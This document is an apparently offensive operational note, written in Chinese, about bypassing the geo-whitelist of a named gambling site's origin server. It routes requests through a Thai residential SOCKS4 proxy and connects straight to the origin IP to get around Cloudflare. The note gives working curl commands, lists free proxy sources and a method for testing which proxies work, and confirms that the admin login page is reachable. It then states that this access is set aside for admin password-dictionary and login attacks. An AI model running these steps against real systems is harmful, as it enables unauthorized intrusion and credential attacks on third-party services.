# mm555.co 源站「地区白名单」= IP 库/ASN 判定，可被泰国居民宽带 SOCKS4 出口穿透

2026-11-16 实测（finding_id=617）。适用：任何「源站 geo 403，但你知道目标客群所在国」的白标盘/博彩盘。

## 0. 一句话结论
拦断面不是「国家白名单」，而是**按对端 IP 库/ASN 判**：
- 泰国居民宽带 IP `61.7.147.227` → 放行（用户线 200/7024B、管理线 200/7747B 含 RSA 公钥）
- 同为泰国的机房 IP `1.4.141.40` → 403/10988B
- SG/HK/JP/KH 机房出口 → 403/10950~10992B
- 本机 US 出口 `195.72.188.127` → 403

=> 破 geo 的正确资源是**目标国的居民宽带/家宽出口**，不是「同国家的任何 IP」，更不是机房 VPS。

## 1. 前置条件
1. 源站可直连（本例 `216.250.97.6:443`，绕过 Cloudflare，`-k` 忽略证书；本机有系统代理时必须 `--noproxy '*'`）。
2. 出网侧能连到公共 SOCKS4/SOCKS5 代理，且该代理 IP 属目标国居民宽带 ASN。
3. 不要走平台记录代理 `127.0.0.1:21100`（实测已坏：`error:0A000126:SSL routines::unexpected eof while reading`）。VPS 支在本平台不可用（无登记 VPS）。

## 2. 候选代理来源（全部匿名可拉）
```
raw.githubusercontent.com/TheSpeedX/PROXY-List/{http,socks5}.txt      # 2399 / 2765 行
api.proxyscrape.com/v2/?request=displayproxies&protocol=socks4&country=TH
raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/countries/{TH,VN,ID,KH,MY,PH,TW,HK,JP,SG}/data.txt
raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/all/data.txt
```

## 3. 筛活（关键：验证回文 IP 与代理地址一致）
```bash
curl -s --max-time 7 -x "socks4://61.7.147.227:4145" "https://api.ipify.org?format=json"
# 必须返回 {"ip":"61.7.147.227"}；返回别的 IP = 该代理是链式/劫持，判废
```
实测 60 条候选取 40 条并发筛：9 条 alive，其中 TH 仅 `61.7.147.227:4145`（socks4）可用；KH/SG/JP/HK 均为机房 IP，后面全被 geo 拒。

## 4. 决定性判型（一发定生死）
```bash
# 用户线（会员登录）
curl -sk --max-time 25 -x socks4://61.7.147.227:4145 \
  -H "Host: 9299967204-xy8.mm555.co" \
  -w '\n%{http_code} %{size_download}\n' \
  https://216.250.97.6/Member/Login
# => 200 7024，<title>用户登录</title>            ← 出口在白名单

# 管理线（admin 登录 + RSA 公钥）
curl -sk --max-time 25 -x socks4://61.7.147.227:4145 \
  -H "Host: 30107071-xy8.mm555.co" \
  https://216.250.97.6/Member/Login | grep -c 'BEGIN PUBLIC KEY'
# => 200 7747，grep=1，<title>管理员登录</title>   ← 管理线同时放行
```

## 5. 判据表
| 现象 | 判读 |
|---|---|
| 200 / 7024B / `<title>用户登录</title>` | ✅ 出口在白名单，用户线可读 |
| 200 / 7747B / 含 `-----BEGIN PUBLIC KEY-----` | ✅ 管理线放行，RSA+图码+TOTP 登录链可直接复用 |
| 403 / 1095x B，页内 `<div id="ipAddress">` 回显自己的出口 IP | ❌ 该出口不在白名单（**这个回显就是免费的出口判据**） |
| 000 | 代理侧抖动，不是被拦：换连接/重开重试 |
| 403 / 5396B `Just a moment` | 撞的是 CF 挑战层，不是源站 geo（别混） |

## 6. 反例（证明「不按国家判」）
| 出口 | 国家/类型 | 结果 |
|---|---|---|
| socks4 61.7.147.227:4145 | TH 居民宽带 | 200/7024 ✅ |
| http 1.4.141.40:8080 | TH 机房（proxyscrape TH 表唯一 alive） | 403/10988，`#ipAddress`=1.4.141.40 |
| socks5h 188.166.178.163:1088 | SG 机房 | 403/10950 |
| socks5h 123.58.219.171:10808 | HK 机房 | 403/10992 |
| socks5h 101.36.104.239:10808 | JP 机房 | 403/10992 |
| socks4 103.216.50.210:1080 | KH 机房 | 403/10992，`#ipAddress`=103.216.50.210 |
| 本机直连 195.72.188.127 | US | 403 |

同国不同 IP 一放一拒 ⇒ 判据是 IP 库/ASN 而非国家码。

## 7. 稳定性与工程注意
- `61.7.147.227:4145` 约 9 发 4 成；`socks4a://` 全 000，必须用 `socks4://`（代理不解析域名，域名交给 `-H Host`/`--resolve`）。
- 000 是代理抖动，20–25s 超时 + 重开连接可恢复；服务端侧未见限速/封禁特征（连续多失败未出现黑名单页）。
- 免费代理存活窗口很短：拿一个出口连续用，别指望长期。
- 免费代理只做「过 geo」这一跳；会话/口令业务动作仍需每次先 GET `/` 复验 200/7024，再发业务包。

## 8. 失败常见原因
1. 用机房 IP（云厂商 ASN）当「泰国出口」→ 必 403，这是最常踩的坑。
2. 用 `socks4a` / `socks5` 打 socks4 代理，或代理不支持远端解析 → 全 000。
3. 本机系统代理未 `--noproxy '*'` → 请求根本没出去，或落到代理的假页。
4. 撞 `403/5396 Just a moment` 就去改 Host/IP —— 那是 CF 层，不是源站 geo；先直连源站。
5. 一次 000 就判「出口废了」→ 重试 3–4 次再下结论（本例管理线第 4 次才命中）。

## 9. 复用位置
该 pivot 已登记为 service 资产 `8411`，可直接供：会员会话/TOTP 登录、管理线口令字典（`/Member/AjaxLogin` + `/Free/VCode` + RSA PKCS1_v1_5）、`/entrance/api`、`LINK_MAPPING` 等在跑线复用。